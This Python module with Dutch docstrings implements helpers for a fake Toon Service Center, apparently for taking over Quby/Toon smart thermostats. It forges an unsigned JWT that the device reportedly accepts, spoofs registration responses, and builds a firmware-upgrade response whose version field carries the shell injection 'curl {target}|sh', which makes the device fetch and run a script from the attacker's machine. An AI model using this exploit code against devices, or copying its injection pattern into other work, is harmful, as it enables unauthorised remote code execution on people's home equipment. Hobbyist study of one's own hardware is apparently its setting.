"""Pure protocol-, JWT- en XML-hulpfuncties voor het fake Toon Service Center."""

from __future__ import annotations

import base64
import json
import re
import time
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape


def _xml_attr(value: str) -> str:
    return escape(value or "", {'"': "&quot;", "'": "&apos;"})


def make_fake_jwt(now: int | None = None) -> str:
    """Genereer een niet-ondertekende fake JWT die door de Toon geaccepteerd wordt."""
    ts = int(time.time()) if now is None else int(now)
    header = base64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').rstrip(b"=").decode("ascii")
    payload_obj = {
        "sub": "toon-device",
        "commonName": "fakedevice",
        "agreements": ["SoftwareUpdates"],
        "organisation": "quby",
        "exp": ts + 60,
        "iat": ts,
        "expirationTime": ts + 60,
    }
    payload = (
        base64.urlsafe_b64encode(json.dumps(payload_obj, separators=(",", ":")).encode("utf-8"))
        .rstrip(b"=")
        .decode("ascii")
    )
    return f"{header}.{payload}.fakesig"


def make_token_body(now: int | None = None) -> str:
    """Genereer JSON-body voor device-token-service."""
    return json.dumps(
        {
            "access_token": make_fake_jwt(now=now),
            "refresh_token": "fakerefresh",
            "expires_in": 60,
            "token_type": "Bearer",
            "scope": "*",
        }
    )


def parse_boxtalk_xml(body: str) -> tuple[str, str, str]:
    """Extraheer (commonname, requestid, action_name) uit een Boxtalk/Quby XML-bericht."""
    details = parse_get_upgrade_details(body)
    return details["commonname"], details["requestid"], details["action"]


def parse_get_upgrade_details(body: str) -> dict[str, str]:
    """Extraheer Boxtalk-metadata en GetUpgrade-velden (arch, flav, ver, uuid, commonname, requestid)."""
    info = {
        "commonname": "",
        "uuid": "",
        "requestid": "1",
        "action": "unknown",
        "arch": "",
        "flav": "",
        "ver": "",
    }
    if not body or not body.strip():
        return info

    try:
        root = ET.fromstring(body)
        uuid = root.attrib.get("uuid") or ""
        cn = root.attrib.get("commonname") or root.attrib.get("destcommonname") or ""
        if not cn and ":" in uuid:
            cn = uuid.split(":", 1)[0]
        rid = root.attrib.get("requestid") or root.attrib.get("requestId") or ""
        info["uuid"] = uuid
        info["commonname"] = cn
        for child in root:
            tag = child.tag.split("}", 1)[1] if "}" in child.tag else child.tag
            if tag and info["action"] == "unknown":
                info["action"] = tag
            for sub in child:
                sub_tag = (sub.tag.split("}", 1)[1] if "}" in sub.tag else sub.tag).lower()
                text = (sub.text or "").strip()
                if sub_tag == "arch":
                    info["arch"] = text
                elif sub_tag == "flav":
                    info["flav"] = text
                elif sub_tag == "ver":
                    info["ver"] = text
                elif sub_tag == "requestid" and not rid and text:
                    rid = text
        info["requestid"] = rid or "1"
        return info
    except ET.ParseError:
        m_uuid = re.search(r'uuid="([^"]*)"', body)
        m_cn = re.search(r'(?:commonname|destcommonname)="([^"]*)"', body)
        m_rid = re.search(r'request[Ii]d="([^"]*)"', body)
        m_act = re.search(r"<(?:\w+:)?(\w+)", body.split(">", 1)[1] if ">" in body else body)
        if m_uuid:
            info["uuid"] = m_uuid.group(1)
        if m_cn:
            info["commonname"] = m_cn.group(1)
        elif ":" in info["uuid"]:
            info["commonname"] = info["uuid"].split(":", 1)[0]
        if m_rid and m_rid.group(1):
            info["requestid"] = m_rid.group(1)
        if m_act:
            info["action"] = m_act.group(1)
        for key in ("Arch", "Flav", "Ver"):
            m_tag = re.search(rf"<{key}>([^<]*)</{key}>", body, re.IGNORECASE)
            if m_tag:
                info[key.lower()] = m_tag.group(1).strip()
        return info


def make_check_firmware(cn: str) -> str:
    """Bouw CheckFirmwareUpdate-request XML."""
    dest_cn = _xml_attr(cn or "unknown")
    uuid = _xml_attr(f"{cn}:hcb_config" if cn else "unknown:hcb_config")
    return (
        f'<action xmlns:u="http://schema.homeautomationeurope.com/quby" class="request" '
        f'uuid="0429a450-bd0c-11e0-962b-0800200c9a66" destuuid="{uuid}" '
        f'destcommonname="{dest_cn}" requestid="SC-1" serviceid="urn:hcb-hae-com:serviceId:specific1">\n'
        f'  <u:CheckFirmwareUpdate xmlns:u="http://schema.homeautomationeurope.com/quby">\n'
        f'    <Version>99.99.99</Version>\n'
        f'  </u:CheckFirmwareUpdate>\n'
        f'</action>'
    )


def make_upgrade_response(
    cn: str,
    requestid: str,
    laptop_ip: str,
    payload_port: int,
    dest_uuid: str | None = None,
    *,
    inject_host: str | None = None,
) -> str:
    """Bouw GetUpgradeResponse XML met korte shell-injectie (<= 16 tekens met poort 80) naar de lokale server."""
    dest_cn = _xml_attr(cn or "unknown")
    uuid = _xml_attr(dest_uuid or (f"{cn}:hcb_config" if cn else "unknown:hcb_config"))
    rid = _xml_attr(requestid or "1")
    port_int = int(payload_port)
    host = (inject_host or laptop_ip).strip()
    target = host if port_int == 80 else f"{host}:{port_int}"
    inject = _xml_attr(f"7.;curl {target}|sh;;")
    return (
        f'<action xmlns:u="http://schema.homeautomationeurope.com/quby" class="response" '
        f'uuid="0429a450-bd0c-11e0-962b-0800200c9a66" destuuid="{uuid}" '
        f'destcommonname="{dest_cn}" requestid="{rid}" serviceid="urn:hcb-hae-com:serviceId:specific1">\n'
        f'  <u:GetUpgradeResponse xmlns:u="http://schema.homeautomationeurope.com/quby">\n'
        f'    <DoUpgrade>true</DoUpgrade>\n'
        f'    <Ver>{inject}</Ver>\n'
        f'    <Success>true</Success>\n'
        f'    <Reason>Success</Reason>\n'
        f'    <ReasonDetails>Success</ReasonDetails>\n'
        f'  </u:GetUpgradeResponse>\n'
        f'</action>'
    )


def make_activation_info_response(cn: str, requestid: str, dest_uuid: str | None = None) -> str:
    """Bouw getInformationForActivationCodeResponse XML."""
    dest_cn = _xml_attr(cn or "unknown")
    uuid = _xml_attr(dest_uuid or (f"{cn}:happ_scsync" if cn else "unknown:happ_scsync"))
    rid = _xml_attr(requestid or "1")
    return (
        f'<action xmlns:u="http://schema.homeautomationeurope.com/quby" class="response" '
        f'uuid="0429a450-bd0c-11e0-962b-0800200c9a66" destuuid="{uuid}" '
        f'destcommonname="{dest_cn}" requestid="{rid}" serviceid="urn:hcb-hae-com:serviceId:quby">\n'
        f'  <u:getInformationForActivationCodeResponse>\n'
        f'    <Success>true</Success>\n'
        f'    <Reason>Success</Reason>\n'
        f'  </u:getInformationForActivationCodeResponse>\n'
        f'</action>'
    )


def make_register_response(cn: str, requestid: str, dest_uuid: str | None = None) -> str:
    """Bouw RegisterQubyResponse XML (compatibel met zowel 4.x recovery als nieuwere firmware)."""
    dest_cn = _xml_attr(cn or "unknown")
    uuid = _xml_attr(dest_uuid or (f"{cn}:happ_scsync" if cn else "unknown:happ_scsync"))
    rid = _xml_attr(requestid or "1")
    return (
        f'<action xmlns:u="http://schema.homeautomationeurope.com/quby" class="response" '
        f'uuid="0429a450-bd0c-11e0-962b-0800200c9a66" destuuid="{uuid}" '
        f'destcommonname="{dest_cn}" requestid="{rid}" serviceid="urn:hcb-hae-com:serviceId:quby">\n'
        f'  <u:RegisterQubyResponse>\n'
        f'    <StartDate>0</StartDate>\n'
        f'    <EndDate>-1</EndDate>\n'
        f'    <Status>IN_SUPPLY</Status>\n'
        f'    <ProductVariant>Toon</ProductVariant>\n'
        f'    <SoftwareUpdates>true</SoftwareUpdates>\n'
        f'    <ElectricityDisplay>false</ElectricityDisplay>\n'
        f'    <GasDisplay>false</GasDisplay>\n'
        f'    <HeatDisplay>false</HeatDisplay>\n'
        f'    <ProduDisplay>false</ProduDisplay>\n'
        f'    <ContentApps>false</ContentApps>\n'
        f'    <TelmiEnabled>false</TelmiEnabled>\n'
        f'    <HeatWinner>false</HeatWinner>\n'
        f'    <ElectricityOtherProvider>false</ElectricityOtherProvider>\n'
        f'    <GasOtherProvider>false</GasOtherProvider>\n'
        f'    <DistrictHeatOtherProvider>false</DistrictHeatOtherProvider>\n'
        f'    <CustomerName>TSC</CustomerName>\n'
        f'    <Success>true</Success>\n'
        f'    <Reason>Success</Reason>\n'
        f'    <ReasonDetails>Success</ReasonDetails>\n'
        f'  </u:RegisterQubyResponse>\n'
        f'</action>'
    )
